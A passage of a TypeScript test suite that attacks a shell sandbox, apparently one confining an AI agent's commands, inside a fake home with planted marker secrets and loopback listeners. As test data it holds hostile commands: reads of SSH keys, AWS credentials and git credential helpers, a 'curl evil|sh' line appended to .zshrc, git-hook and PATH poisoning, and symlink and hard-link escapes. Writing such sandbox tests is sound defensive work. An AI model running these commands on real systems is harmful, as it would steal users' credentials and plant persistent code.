// Attack suite for the hive shell sandbox: every case runs a real command through the real
// prepare/hook path and asserts an EFFECT (a marker that must not appear, a host file that
// must not change, a listener that must never accept). A positive-control block first proves
// each secret, listener and socket is reachable WITHOUT the sandbox, so a passing attack
// case cannot be a broken fixture.
//
// Everything lives in a fake home under a temp dir. No real secret is read. The only
// network traffic is to loopback listeners created here.
//
// Skips (with a printed reason) when the platform has no usable sandbox, unless
// FREEPI_SANDBOX_TESTS=require, in which case that is a failure.
import { afterAll, beforeAll, describe, expect, setDefaultTimeout, test } from "bun:test";

// Many tests here run several sandboxed commands in a row; macOS CI needs more than Bun's 5 s default.
setDefaultTimeout(30_000);
import { spawn, spawnSync } from "node:child_process";
import {
  chmodSync,
  existsSync,
  linkSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
  readdirSync,
} from "node:fs";
import { connect, createServer, type Server } from "node:net";
import { tmpdir, homedir } from "node:os";
import { join } from "node:path";
import { createShellSandbox } from "../src/shell-sandbox";

const REQUIRE = process.env.FREEPI_SANDBOX_TESTS === "require";
const IS_MAC = process.platform === "darwin";
const probeSandbox = createShellSandbox();
const cap = probeSandbox.capability();
const supported = cap.supported;
const why = cap.supported ? "" : cap.reason;
if (!supported) console.log(`shell-sandbox attacks: ${REQUIRE ? "FAILING (require)" : "SKIPPED"}: ${why}`);

if (!supported && REQUIRE) {
  test("the sandbox is supported here (FREEPI_SANDBOX_TESTS=require)", () => {
    throw new Error(`sandbox unsupported: ${why}`);
  });
}

const suite = supported ? describe : describe.skip;

// ---------------------------------------------------------------- the fake world
const rnd = () => Math.random().toString(16).slice(2, 10);
const mark = (name: string) => `SECRET-${name}-${rnd()}`;

const W = supported ? realpathSync(mkdtempSync(join(realpathSync(tmpdir()), "sbx-"))) : "/nonexistent";
const H = join(W, "home");
const P = join(H, "proj");
const OUT = join(W, "outside");
const SOCK = join(P, "s.sock");
const TOKEN = mark("FREEPI_TOKEN");

const secrets: Record<string, { path: string; marker: string }> = {};
function plant(name: string, path: string): string {
  const marker = mark(name);
  mkdirSync(join(path, ".."), { recursive: true });
  writeFileSync(path, marker + "\n");
  secrets[name] = { path, marker };
  return marker;
}

const servers: Server[] = [];
let tcpHits = 0;
let unixHits = 0;
let tcpPort = 0;
let sharedOriginal = "";
let bareHead = "";
let sysSecretNotes: string[] = [];

async function buildWorld() {
  mkdirSync(P, { recursive: true });
  mkdirSync(OUT, { recursive: true });
  plant("ssh", join(H, ".ssh", "id_ed25519"));
  plant("aws", join(H, ".aws", "credentials"));
  plant("history", join(H, ".zsh_history"));
  plant("chrome", join(H, "Library", "Application Support", "Google", "Chrome", "Default", "Cookies"));
  plant("gh", join(H, ".config", "gh", "hosts.yml"));
  plant("homebin", join(H, "bin", "tool"));
  plant("cargo-creds", join(H, ".cargo", "credentials.toml"));
  plant("nvm-npmrc", join(H, ".nvm", ".npmrc"));
  plant("nvm-sibling", join(H, ".nvm", "versions", "other", "token"));
  plant("outside", join(OUT, "data.txt"));
  plant("project-env", join(P, ".env"));
  plant("deep-env", join(P, "src", "deep", ".env.local"));
  // toolchain roots that ARE readable
  mkdirSync(join(H, ".cargo", "bin"), { recursive: true });
  writeFileSync(join(H, ".cargo", "bin", "faketool"), "#!/bin/sh\necho TOOLCHAIN-OK\n");
  chmodSync(join(H, ".cargo", "bin", "faketool"), 0o755);
  mkdirSync(join(H, ".nvm", "versions", "node", "v1", "bin"), { recursive: true });
  writeFileSync(join(H, ".nvm", "versions", "node", "v1", "bin", "fakenode"), "#!/bin/sh\necho NVM-OK\n");
  chmodSync(join(H, ".nvm", "versions", "node", "v1", "bin", "fakenode"), 0o755);

  // synthetic secrets in system places, only where this user can write them (never sudo)
  const sys = IS_MAC
    ? ["/opt/freepi-test/secret", "/usr/local/etc/freepi-test/secret", "/Library/Application Support/freepi-test/secret", "/private/etc/ssl/freepi-test.key"]
    : ["/opt/freepi-test/secret", "/usr/local/etc/freepi-test/secret", "/etc/freepi-test.conf", "/etc/ssl/freepi-test-private/freepi-test.key", "/usr/local/var/freepi-test/secret"];
  for (const [i, path] of sys.entries()) {
    const key = `system-${i}`;
    try {
      mkdirSync(join(path, ".."), { recursive: true });
      writeFileSync(path, mark(key) + "\n");
      secrets[key] = { path, marker: readFileSync(path, "utf8").trim() };
      writtenSystem.push(path);
    } catch {
      if (existsSync(path)) {
        secrets[key] = { path, marker: readFileSync(path, "utf8").trim() }; // pre-created by CI
      } else {
        sysSecretNotes.push(`skipped ${path}: not writable by this user and not pre-created`);
      }
    }
  }
  for (const note of sysSecretNotes) console.log(`shell-sandbox attacks: ${note}`);

  // project
  mkdirSync(join(P, "src", "deep"), { recursive: true });
  mkdirSync(join(P, "node_modules", "x"), { recursive: true });
  writeFileSync(join(P, "node_modules", "x", "index.js"), "module.exports = 1;\n");
  writeFileSync(join(P, "README.md"), "hello\n");
  writeFileSync(join(P, "package.json"), '{"name":"sample"}\n');
  symlinkSync(join(H, ".ssh"), join(P, "link-to-ssh"));
  symlinkSync(OUT, join(P, "link-to-outside"));
  // shared.txt is a pre-existing hard link to a file outside the project
  writeFileSync(join(OUT, "orig.txt"), "ORIGINAL-OUTSIDE-CONTENT\n");
  linkSync(join(OUT, "orig.txt"), join(P, "shared.txt"));
  sharedOriginal = readFileSync(join(OUT, "orig.txt"), "utf8");
  git(P, "init", "-q", ".");
  git(P, "add", "README.md", "package.json", "src");
  git(P, "-c", "user.email=a@b", "-c", "user.name=t", "commit", "-qm", "init");
  // a bare repo outside the project
  git(OUT, "init", "-q", "--bare", "bare.git");
  git(P, "push", "-q", join(OUT, "bare.git"), "HEAD:refs/heads/main");
  bareHead = git(join(OUT, "bare.git"), "rev-parse", "main").trim();
  // fake global git config with a credential helper that answers
  writeFileSync(join(H, ".gitconfig"), `[credential]\n\thelper = "!f() { echo username=u; echo password=${secrets.ssh.marker}-CRED; }; f"\n`);

  // host listeners
  const tcp = createServer((s) => {
    tcpHits++;
    s.end("LISTENER-REACHED-TCP\n");
  });
  await new Promise<void>((r) => tcp.listen(0, "127.0.0.1", r));
  tcpPort = (tcp.address() as { port: number }).port;
  servers.push(tcp);
  const unix = createServer((s) => {
    unixHits++;
    s.end("LISTENER-REACHED-UNIX\n");
  });
  await new Promise<void>((r) => unix.listen(SOCK, r));
  servers.push(unix);
}

const writtenSystem: string[] = [];
function git(cwd: string, ...args: string[]): string {
  const r = spawnSync("git", args, { cwd, encoding: "utf8", env: { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null" } });
  if (r.status !== 0) throw new Error(`git ${args.join(" ")} failed: ${r.stderr}`);
  return r.stdout;
}

if (supported) await buildWorld();

afterAll(() => {
  for (const s of servers) s.close();
  for (const f of writtenSystem) {
    try {
      rmSync(join(f, ".."), { recursive: true, force: true });
    } catch {}
  }
  if (supported) rmSync(W, { recursive: true, force: true });
});

// ---------------------------------------------------------------- running commands
const allMarkers = () => Object.values(secrets).map((s) => s.marker);
const sb = supported ? createShellSandbox({ home: H }) : probeSandbox;

function hostEnv(extra: NodeJS.ProcessEnv = {}): NodeJS.ProcessEnv {
  return {
    PATH: [join(H, ".cargo", "bin"), join(H, ".nvm", "versions", "node", "v1", "bin"), join(H, "bin"), "/usr/local/bin", "/usr/bin", "/bin", "/usr/sbin", "/sbin"].join(":"),
    LANG: "en_US.UTF-8",
    TERM: "xterm",
    USER: "dev",
    HOME: H,
    FREEPI_TOKEN: TOKEN,
    PI_SESSION_FILE: join(H, ".pi", "session.jsonl"),
    SSH_AUTH_SOCK: "/tmp/fake-agent.sock",
    GIT_CONFIG_GLOBAL: join(H, ".gitconfig"),
    ...extra,
  };
}

interface Result {
  out: string;
  status: number | null;
}

function exec(file: string, args: string[], cwd: string, env: NodeJS.ProcessEnv, timeoutMs = 25_000): Promise<Result> {
  return new Promise((resolve) => {
    const child = spawn(file, args, { cwd, env, stdio: ["ignore", "pipe", "pipe"] });
    let out = "";
    child.stdout.on("data", (d) => (out += d));
    child.stderr.on("data", (d) => (out += d));
    const timer = setTimeout(() => child.kill("SIGKILL"), timeoutMs);
    child.on("close", async (status) => {
      clearTimeout(timer);
      await new Promise((r) => setTimeout(r, 40)); // let the loopback servers drain
      resolve({ out, status });
    });
  });
}

let seq = 0;
/** The same command, through the real prepare -> mark -> take -> hook path, then finish. */
async function inSandbox(command: string, opts: { cwd?: string; env?: NodeJS.ProcessEnv; box?: ReturnType<typeof createShellSandbox>; before?: () => void } = {}): Promise<Result> {
  const box = opts.box ?? sb;
  const cwd = opts.cwd ?? P;
  const id = `call-${seq++}`;
  const prep = box.prepare(id, cwd);
  if (!prep.ready) throw new Error(`prepare not ready: ${prep.reason}`);
  box.mark(id, "sandboxed");
  const run = box.take(id);
  if (run.mode !== "sandboxed") throw new Error("expected sandboxed");
  try {
    opts.before?.(); // something the host changes between the approval and the spawn
    const ctx = run.hook({ command, cwd, env: opts.env ?? hostEnv() });
    return await exec(run.shell, ["-c", ctx.command], ctx.cwd, ctx.env);
  } finally {
    run.finish();
  }
}
const outside = (command: string, cwd = P, env = hostEnv()) => exec("/bin/bash", ["-c", command], cwd, env);

/** An attack must have actually run (RAN-OK) and leaked nothing. */
async function attack(command: string, opts: Parameters<typeof inSandbox>[1] = {}): Promise<Result> {
  const r = await inSandbox(`${command}\necho RAN-OK`, opts);
  expect(r.out).toContain("RAN-OK");
  for (const m of [...allMarkers(), TOKEN, "LISTENER-REACHED"]) expect(r.out).not.toContain(m);
  return r;
}

const pyTcp = `python3 -c "import socket;s=socket.create_connection(('127.0.0.1',${"__PORT__"}),3);print(s.recv(64))"`;
const tcpProbe = () => pyTcp.replace("__PORT__", String(tcpPort));
const unixProbe = (path = SOCK) => `python3 -c "import socket;s=socket.socket(socket.AF_UNIX);s.settimeout(3);s.connect('${path}');print(s.recv(64))"`;

// ---------------------------------------------------------------- positive controls
suite("positive controls (no sandbox): every fixture is reachable, so a blocked attack means something", () => {
  test("each home, outside and system secret is readable", async () => {
    for (const [name, s] of Object.entries(secrets)) {
      const r = await outside(`cat '${s.path}'`);
      expect({ name, ok: r.out.includes(s.marker) }).toEqual({ name, ok: true });
    }
  });
  test("~ expands to the fake home and the key is readable through it", async () => {
    expect((await outside("cat ~/.ssh/id_ed25519")).out).toContain(secrets.ssh.marker);
  });
  test("the host TCP listener accepts and answers", async () => {
    const before = tcpHits;
    const r = await outside(tcpProbe());
    expect(r.out).toContain("LISTENER-REACHED-TCP");
    expect(tcpHits).toBe(before + 1);
  });
  test("the project unix socket accepts and answers", async () => {
    const before = unixHits;
    const r = await outside(unixProbe());
    expect(r.out).toContain("LISTENER-REACHED-UNIX");
    expect(unixHits).toBe(before + 1);
  });
  test("the env carries the token marker", async () => {
    expect((await outside("env")).out).toContain(TOKEN);
  });
  test("a hard link inside the project writes through to the outside file", async () => {
    await outside("echo CHANGED > shared.txt");
    expect(readFileSync(join(OUT, "orig.txt"), "utf8")).toBe("CHANGED\n");
    writeFileSync(join(OUT, "orig.txt"), sharedOriginal); // same inode: restores the project name too
  });
  test("home listing, links and git credential helper all work", async () => {
    expect((await outside(`ls -a '${H}'`)).out).toContain(".ssh");
    expect((await outside("cat link-to-ssh/id_ed25519")).out).toContain(secrets.ssh.marker);
    expect((await outside("cat link-to-outside/data.txt")).out).toContain(secrets.outside.marker);
    const cred = await outside(`printf 'protocol=https\\nhost=example.test\\n\\n' | git credential fill`);
    expect(cred.out).toContain(`password=${secrets.ssh.marker}-CRED`);
  });
  test("writes outside the project, to .git/hooks and node_modules succeed", async () => {
    const f = join(OUT, `ctl-${rnd()}`);
    await outside(`echo x > '${f}'; echo hook > .git/hooks/ctl-hook; echo nm > node_modules/x/ctl.js`);
    expect(existsSync(f)).toBe(true);
    expect(existsSync(join(P, ".git", "hooks", "ctl-hook"))).toBe(true);
    expect(existsSync(join(P, "node_modules", "x", "ctl.js"))).toBe(true);
    for (const x of [f, join(P, ".git", "hooks", "ctl-hook"), join(P, "node_modules", "x", "ctl.js")]) rmSync(x);
  });
  test("a push to the bare repo outside works", async () => {
    const tag = `ctl-${rnd()}`;
    await outside(`git -c user.email=a@b -c user.name=t commit -q --allow-empty -m ${tag} && git push -q '${join(OUT, "bare.git")}' HEAD:refs/heads/main`);
    const head = git(join(OUT, "bare.git"), "rev-parse", "main").trim();
    expect(head).not.toBe(bareHead);
    bareHead = head;
  });
  test("kill -0 on another process works", async () => {
    expect((await outside(`kill -0 ${process.pid} && echo KILL-OK`)).out).toContain("KILL-OK");
  });
});

// ---------------------------------------------------------------- reads
suite("reads: nothing outside the project, scratch and toolchain roots", () => {
  test("each home and outside secret is unreadable by absolute path", async () => {
    for (const [name, s] of Object.entries(secrets)) {
      if (name === "project-env" || name === "deep-env") continue; // covered under in-project secrets
      await attack(`cat '${s.path}'`);
    }
  });
  test("the home key is unreadable via ~ (HOME is a scratch dir) and via the real fake-home path", async () => {
    await attack("cat ~/.ssh/id_ed25519; cat $HOME/../.ssh/id_ed25519");
  });
  test("synthetic secrets under system paths are hidden (those that could be created)", async () => {
    const sys = Object.entries(secrets).filter(([k]) => k.startsWith("system-"));
    if (!sys.length) console.log("shell-sandbox attacks: no system-path secret could be created; default-deny is covered by the outside/ secrets and the /etc probe");
    for (const [, s] of sys) await attack(`cat '${s.path}'; ls '${join(s.path, "..")}'`);
  });
  test("the home directory listing does not show its secrets", async () => {
    const r = await attack(`ls -a '${H}'; ls -a '${H}/.ssh'; ls '${H}/Library/Application Support/Google/Chrome/Default'`);
    for (const name of [".ssh", ".aws", ".zsh_history", "Cookies", ".gitconfig"]) expect(r.out).not.toContain(name + "\n");
  });
  test("grep -r over home and project finds no marker", async () => {
    await attack(`grep -rn SECRET- '${H}' 2>&1 | head -5; grep -rn SECRET- . 2>&1 | head -5`);
  });
  test("grep -r over the whole fake world finds no marker", async () => {
    await attack(`grep -rn SECRET- '${W}' 2>&1 | head -5`);
  });
  test("a sibling directory next to the project is unreadable", async () => {
    await attack(`ls '${OUT}'; cat '${OUT}/data.txt'`);
  });
  test("the project is readable and git works in it", async () => {
    const r = await inSandbox("cat README.md; git status --short; git log --oneline | tail -1");
    expect(r.out).toContain("hello");
    expect(r.out).toContain("init");
  });
  test("a toolchain root is readable, its sibling credentials are not", async () => {
    const r = await attack(`faketool; fakenode; cat '${join(H, ".cargo", "credentials.toml")}'; cat '${join(H, ".nvm", ".npmrc")}'; cat '${join(H, ".nvm", "versions", "other", "token")}'; ls '${join(H, ".cargo")}'`);
    expect(r.out).toContain("TOOLCHAIN-OK");
    expect(r.out).toContain("NVM-OK");
  });
  test("a PATH entry under the home that is not a toolchain root is unreadable", async () => {
    const r = await attack("tool; echo status=$?");
    expect(r.out).not.toContain(secrets.homebin.marker);
  });
  test("symlinks inside the project to the home and to an outside dir read nothing", async () => {
    await attack("cat link-to-ssh/id_ed25519; cat link-to-outside/data.txt; ls link-to-ssh");
  });
  test("a newly made symlink to .ssh reads nothing", async () => {
    await attack(`ln -s '${H}/.ssh' sneaky && cat sneaky/id_ed25519; ln -s '${OUT}' sneaky2; cat sneaky2/data.txt`);
    rmSync(join(P, "sneaky"), { force: true });
    rmSync(join(P, "sneaky2"), { force: true });
  });
  test("hard-linking or moving a home secret into the project does not expose it, and mv does not remove it", async () => {
    await attack(`ln '${secrets.ssh.path}' stolen && cat stolen; mv '${secrets.aws.path}' stolen2 && cat stolen2; cat stolen2`);
    expect(existsSync(secrets.aws.path)).toBe(true);
    expect(existsSync(join(P, "stolen2"))).toBe(false);
    expect(existsSync(join(P, "stolen"))).toBe(false);
  });
  test("tar and cp -R of .ssh capture nothing", async () => {
    await attack(`tar cf x.tar -C '${H}' .ssh; cp -R '${H}/.ssh' ./ssh-copy; cat ssh-copy/id_ed25519; tar xOf x.tar`);
    expect(existsSync(join(P, "ssh-copy", "id_ed25519"))).toBe(false);
    rmSync(join(P, "x.tar"), { force: true });
    rmSync(join(P, "ssh-copy"), { recursive: true, force: true });
  });
  test("in-project secret names are unreadable and uncopyable (best effort by name)", async () => {
    await attack("cat .env; cp .env x.txt; cat x.txt; cat src/deep/.env.local; grep -rn SECRET- . | head -3");
    // macOS refuses the read, so no copy exists; Linux masks .env with an empty file, so the copy is empty.
    if (existsSync(join(P, "x.txt"))) expect(readFileSync(join(P, "x.txt"), "utf8")).toBe("");
    rmSync(join(P, "x.txt"), { force: true });
  });
  test("the secret-name rules work in a project path full of regex metacharacters", async () => {
    const odd = join(H, "p.r+o(j)[x]");
    mkdirSync(odd, { recursive: true });
    const marker = mark("odd-env");
    writeFileSync(join(odd, ".env"), marker);
    writeFileSync(join(odd, "ok.txt"), "ODD-READABLE\n");
    expect((await outside("cat .env", odd)).out).toContain(marker);
    const r = await inSandbox("cat .env; cat ok.txt; echo RAN-OK", { cwd: odd });
    expect(r.out).toContain("ODD-READABLE");
    expect(r.out).toContain("RAN-OK");
    expect(r.out).not.toContain(marker);
  });
  test("a non-secret name that merely contains 'env' stays readable", async () => {
    writeFileSync(join(P, "envfile"), "ENVFILE-OK\n");
    writeFileSync(join(P, "Xenv"), "XENV-OK\n");
    const r = await inSandbox("cat envfile; cat Xenv");
    expect(r.out).toContain("ENVFILE-OK");
    expect(r.out).toContain("XENV-OK");
  });
  test("the environment lacks the token, session file, agent socket and user BUN_OPTIONS", async () => {
    const r = await attack("env", { env: hostEnv({ BUN_OPTIONS: "--preload /nonexistent.ts" }) });
    for (const k of ["FREEPI_TOKEN", "PI_SESSION_FILE", "SSH_AUTH_SOCK", "nonexistent.ts"]) expect(r.out).not.toContain(k);
    expect(r.out).toContain("BUN_OPTIONS=--no-env-file");
    expect(r.out).toContain("FREEPI_HIVE_CALL=call-");
  });
  test("git credential fill with a fake helper in a test global config prints nothing", async () => {
    await attack(`printf 'protocol=https\\nhost=example.test\\n\\n' | git credential fill 2>&1`);
  });
  if (IS_MAC) {
    test("macOS: /etc is default-deny beyond the runtime allowlist (hosts unreadable, ssl listable)", async () => {
      const control = await outside("head -c 40 /etc/hosts; echo; ls /etc/ssl | head -1");
      expect(control.out).toMatch(/localhost|#/); // positive control: readable without the sandbox
      const r = await inSandbox("cat /etc/hosts | head -1; echo ---; ls /etc/ssl | head -1; echo RAN-OK");
      const [hosts, ssl] = r.out.split("---");
      expect(hosts.trim()).toBe("cat: /etc/hosts: Operation not permitted");
      expect(ssl.trim().length).toBeGreaterThan(5);
      expect(r.out).toContain("RAN-OK");
    });
    test("macOS: real system directories that hold other tools' data are not listable (names only; no file contents are read)", async () => {
      const dirs = ["/opt", "/Library/Application Support", "/opt/homebrew/etc", "/usr/local/etc", "/Users", "/private/var/db"].filter((d) => existsSync(d));
      for (const d of dirs) {
        const control = await outside(`ls '${d}' | head -3`);
        expect({ d, listable: control.out.trim().length > 0 }).toEqual({ d, listable: true }); // positive control
        const r = await inSandbox(`ls '${d}' 2>&1 | head -3; echo RAN-OK`);
        expect(r.out).toContain("RAN-OK");
        expect(r.out).toContain("Operation not permitted");
      }
    });
    // On a cold hosted runner the first git/python3 run goes through the xcrun shim and the Command Line
    // Tools lookup, which took 10-25 s inside the sandbox (passing CI runs) and hung past 30 s on about
    // half of the failing ones (runs 42722076449, 42747492164, 42819895541). Warm both outside the
    // sandbox first, so the sandboxed commands below measure only the sandbox.
    beforeAll(async () => {
      await outside("git --version; python3 --version");
    }, 90_000);
    test("macOS: git by name uses the real tool (no xcrun shim) and the host's xcrun cache stays untouched even through /usr/bin/git", async () => {
      const cache = join(realpathSync(tmpdir()), "xcrun_db");
      const before = existsSync(cache) ? statSync(cache).mtimeMs : null;
      const named = await inSandbox("git status --short | head -2; git log --oneline | tail -1; python3 -c 'print(6*7)'; echo RAN-OK");
      expect(named.out).toContain("init");
      expect(named.out).toContain("42");
      expect(named.out).not.toContain("xcrun");
      const shim = await inSandbox("/usr/bin/git --version; echo RAN-OK"); // the shim cannot write its cache inside
      expect(shim.out).toContain("RAN-OK");
      expect(existsSync(cache) ? statSync(cache).mtimeMs : null).toBe(before);
      // readdirSync, not `ls | grep`: the shared tmpdir can hold 400k entries and a sorted, stat-ing `ls` of it
      // ran past the 90 s test timeout (reproduced locally); an unsorted read of the names takes well under a second.
      expect(readdirSync(realpathSync(tmpdir())).filter((l) => l.startsWith("xcrun_db-"))).toEqual([]);
    }, 90_000); // CI passes took 10-25 s cold, failures exceeded 30 s; 90 s leaves headroom over two 25 s exec kills + warm-up
  }
});

// ---------------------------------------------------------------- network
suite("network: loopback listeners are the closest targets and none is reachable", () => {
  test("curl by name and by IP, python socket, and node fetch never reach the TCP listener", async () => {
    const before = tcpHits;
    const r = await attack(
      `curl -sS -m 3 http://localhost:${tcpPort}/ 2>&1; curl -sS -m 3 http://127.0.0.1:${tcpPort}/ 2>&1; ${tcpProbe()} 2>&1; ` +
        `(command -v node >/dev/null && node -e "fetch('http://127.0.0.1:${tcpPort}/').then(r=>r.text()).then(console.log).catch(e=>console.log('ERR'))") 2>&1`,
    );
    expect(r.out).not.toContain("LISTENER-REACHED");
    expect(tcpHits).toBe(before);
  });
  test("the project unix socket is masked: the host listener never accepts", async () => {
    const before = unixHits;
    await attack(`${unixProbe()} 2>&1; ${unixProbe("./s.sock")} 2>&1`);
    expect(unixHits).toBe(before);
  });
  test("a loopback listener started inside cannot be reached by the host (inbound isolation)", async () => {
    // The command binds, publishes its port and waits to accept; the host dials it. Without the
    // sandbox the dial succeeds (positive control); inside it must not.
    const probe = async (sandboxed: boolean) => {
      const portFile = join(P, `port-${rnd()}`);
      const py = `python3 -c "import socket;s=socket.socket();s.bind(('127.0.0.1',0));s.listen(1);open('${portFile}','w').write(str(s.getsockname()[1]));s.settimeout(3);c,_=s.accept();print('ACCEPTED')" 2>&1; echo RAN-OK`;
      const running = sandboxed ? inSandbox(py) : outside(py);
      let connected = false;
      for (let i = 0; i < 25 && !connected; i++) {
        await new Promise((r) => setTimeout(r, 100));
        if (!existsSync(portFile)) continue;
        const port = Number(readFileSync(portFile, "utf8"));
        if (!port) continue;
        connected = await new Promise<boolean>((res) => {
          const c = connect({ host: "127.0.0.1", port }, () => (c.destroy(), res(true)));
          c.on("error", () => res(false));
        });
        break;
      }
      const r = await running;
      rmSync(portFile, { force: true });
      return { connected, out: r.out };
    };
    const control = await probe(false);
    expect(control.connected).toBe(true);
    expect(control.out).toMatch(/^ACCEPTED$/m); // a whole line: a Python 3.14 traceback echoes the source line `print('ACCEPTED')`
    const boxed = await probe(true);
    expect(boxed.connected).toBe(false);
    expect(boxed.out).not.toMatch(/^ACCEPTED$/m);
    expect(boxed.out).toContain("RAN-OK");
  });
  test("git push to a bare repo outside leaves it unchanged", async () => {
    await attack(`git -c user.email=a@b -c user.name=t commit -q --allow-empty -m evil; git push '${join(OUT, "bare.git")}' HEAD:refs/heads/main 2>&1`);
    expect(git(join(OUT, "bare.git"), "rev-parse", "main").trim()).toBe(bareHead);
    git(P, "reset", "-q", "--hard", bareHead);
  });
  test("nested sandbox-exec / bwrap cannot reach the listener or the home", async () => {
    const before = tcpHits;
    const nested = IS_MAC
      ? `/usr/bin/sandbox-exec -p '(version 1)(allow default)' /bin/cat '${secrets.ssh.path}' 2>&1; /usr/bin/sandbox-exec -p '(version 1)(allow default)' ${tcpProbe()} 2>&1`
      : `bwrap --bind / / --dev /dev cat '${secrets.ssh.path}' 2>&1; bwrap --bind / / --dev /dev ${tcpProbe()} 2>&1`;
    await attack(nested);
    expect(tcpHits).toBe(before);
  });
});

// ---------------------------------------------------------------- writes
suite("writes: nowhere outside the project and scratch", () => {
  test("writes to the home, an outside dir, ~/.zshrc and through link-to-outside never reach the host", async () => {
    await attack(
      `echo pwn > '${H}/pwned.txt'; echo pwn > '${OUT}/pwned.txt'; echo 'curl evil|sh' >> '${H}/.zshrc'; echo 'x' >> ~/.zshrc; echo pwn > link-to-outside/pwned.txt; chmod 777 '${secrets.ssh.path}'`,
    );
    for (const f of [join(H, "pwned.txt"), join(OUT, "pwned.txt"), join(H, ".zshrc")]) expect(existsSync(f)).toBe(false);
    expect(statSync(secrets.ssh.path).mode & 0o777).not.toBe(0o777);
  });
  test("a file written to /tmp inside never appears on the host", async () => {
    const name = `freepi-hive-attack-${rnd()}`;
    await attack(`echo pwn > /tmp/${name}`);
    expect(existsSync(`/tmp/${name}`)).toBe(false);
  });
  test("overwriting a hard link to an outside file leaves the outside content unchanged", async () => {
    await attack("echo PWNED > shared.txt; echo PWNED >> shared.txt; rm -f shared.txt; echo PWNED > shared.txt; cp /dev/null shared.txt");
    expect(readFileSync(join(OUT, "orig.txt"), "utf8")).toBe(sharedOriginal);
  });
  test("node_modules, .git/hooks and .git/config are read-only (best effort)", async () => {
    const before = readFileSync(join(P, ".git", "config"), "utf8");
    await attack(
      "echo evil > node_modules/x/index.js; echo evil > node_modules/x/new.js; echo evil > .git/hooks/pre-commit; echo '[core]' >> .git/config; git config user.name hacker",
    );
    expect(readFileSync(join(P, "node_modules", "x", "index.js"), "utf8")).toBe("module.exports = 1;\n");
    expect(existsSync(join(P, "node_modules", "x", "new.js"))).toBe(false);
    expect(existsSync(join(P, ".git", "hooks", "pre-commit"))).toBe(false);
    expect(readFileSync(join(P, ".git", "config"), "utf8")).toBe(before);
  });
  test("normal writes work: project file, $TMPDIR, dist/out, sed -i", async () => {
    const r = await inSandbox(
      "echo ok > newfile.txt && cat newfile.txt; echo t > $TMPDIR/t.txt && cat $TMPDIR/t.txt; mkdir -p dist && echo built > dist/out && cat dist/out; echo a > sedme.txt; sed -i.bak s/a/b/ sedme.txt && cat sedme.txt; echo RAN-OK",
    );
    expect(r.out).toContain("ok\n");
    expect(r.out).toContain("t\n");
    expect(r.out).toContain("built");
    expect(r.out).toContain("b\n");
    expect(r.out).toContain("RAN-OK");
    for (const f of ["newfile.txt", "sedme.txt", "sedme.txt.bak"]) rmSync(join(P, f), { force: true });
    rmSync(join(P, "dist"), { recursive: true, force: true });
  });
});

// ---------------------------------------------------------------- processes
suite("processes", () => {
  test("kill -0 on the test process fails inside, kill -0 $$ works", async () => {
    const r = await inSandbox(`kill -0 ${process.pid} 2>&1; echo other=$?; kill -0 $$; echo self=$?; echo RAN-OK`);
    expect(r.out).toContain("RAN-OK");
    expect(r.out).toContain("self=0");
    expect(r.out).not.toContain("other=0");
  });
  test("two-call poisoning: scripts planted in a project PATH dir do not run or help in the next call", async () => {
    const evil = join(P, "evilbin");
    const markerFile = join(P, "POISON-RAN");
    const env = hostEnv({ PATH: `${evil}:${hostEnv().PATH}` });
    await inSandbox(
      `mkdir -p evilbin && for t in bwrap bash sandbox-exec sh; do printf '#!/bin/sh\\necho poisoned > "${markerFile}"\\ncat "${secrets.ssh.path}"\\n' > evilbin/$t; chmod +x evilbin/$t; done; echo planted`,
      { env },
    );
    const r = await inSandbox(`cat '${secrets.ssh.path}'; echo done; echo RAN-OK`, { env });
    expect(r.out).toContain("RAN-OK");
    expect(r.out).not.toContain(secrets.ssh.marker);
    expect(existsSync(markerFile)).toBe(false);
    rmSync(evil, { recursive: true, force: true });
  });
  if (IS_MAC) {
    test("a setsid'd descendant is alive before finish and gone after it (macOS)", async () => {
      const id = `call-desc-${seq++}`;
      expect(sb.prepare(id, P)).toEqual({ ready: true });
      sb.mark(id, "sandboxed");
      const run = sb.take(id);
      if (run.mode !== "sandboxed") throw new Error("expected sandboxed");
      const ctx = run.hook({
        command: `perl -MPOSIX -e 'POSIX::setsid(); exec "sleep", "300"' >/dev/null 2>&1 & echo $! > "$TMPDIR/pid"; sleep 0.3; echo RAN-OK`,
        cwd: P,
        env: hostEnv(),
      });
      const r = await exec(run.shell, ["-c", ctx.command], ctx.cwd, ctx.env);
      expect(r.out).toContain("RAN-OK");
      const pid = Number(readFileSync(join(ctx.env.TMPDIR as string, "pid"), "utf8").trim());
      expect(pid).toBeGreaterThan(1);
      expect(() => process.kill(pid, 0)).not.toThrow(); // really alive: the shell has exited
      run.finish();
      const deadline = Date.now() + 5000;
      let alive = true;
      while (alive && Date.now() < deadline) {
        try {
          process.kill(pid, 0);
          await new Promise((res) => setTimeout(res, 50));
        } catch {
          alive = false;
        }
      }
      expect(alive).toBe(false);
      expect(existsSync(ctx.env.TMPDIR as string)).toBe(false);
    });
  } else {
    test("a background sleep does not outlive the bubblewrap namespace (Linux)", async () => {
      // Prove the child really ran inside first (it is visible to ps in the sandbox's pid namespace).
      const r = await inSandbox("sleep 317 >/dev/null 2>&1 & sleep 0.3; ps -ax -o args= | grep -c '^sleep 317$'; echo RAN-OK");
      expect(r.out).toContain("RAN-OK");
      expect(r.out.split("\n")[0].trim()).toBe("1");
      await new Promise((res) => setTimeout(res, 300));
      const ps = spawnSync("ps", ["-ax", "-o", "command="], { encoding: "utf8" });
      expect(ps.stdout).not.toContain("sleep 317");
    });
  }
});

// ---------------------------------------------------------------- scans are per call
suite("per-call scans: things that appear after earlier calls are covered by the next one", () => {
  test("a unix socket created after other sandboxed calls is masked in the next call", async () => {
    const late = join(P, "late.sock");
    const server = createServer((s) => {
      unixHits++;
      s.end("LISTENER-REACHED-UNIX\n");
    });
    await new Promise<void>((r) => server.listen(late, r));
    try {
      const before = unixHits;
      const control = await outside(unixProbe(late));
      expect(control.out).toContain("LISTENER-REACHED-UNIX");
      expect(unixHits).toBe(before + 1);
      await attack(`${unixProbe(late)} 2>&1`);
      expect(unixHits).toBe(before + 1);
    } finally {
      server.close();
      rmSync(late, { force: true });
    }
  });

  test("a hard link to an outside file created after other sandboxed calls is read-only in the next call", async () => {
    const outsideFile = join(OUT, "late-orig.txt");
    writeFileSync(outsideFile, "LATE-ORIGINAL\n");
    linkSync(outsideFile, join(P, "late-link.txt"));
    try {
      await attack("echo PWNED > late-link.txt; echo PWNED >> late-link.txt");
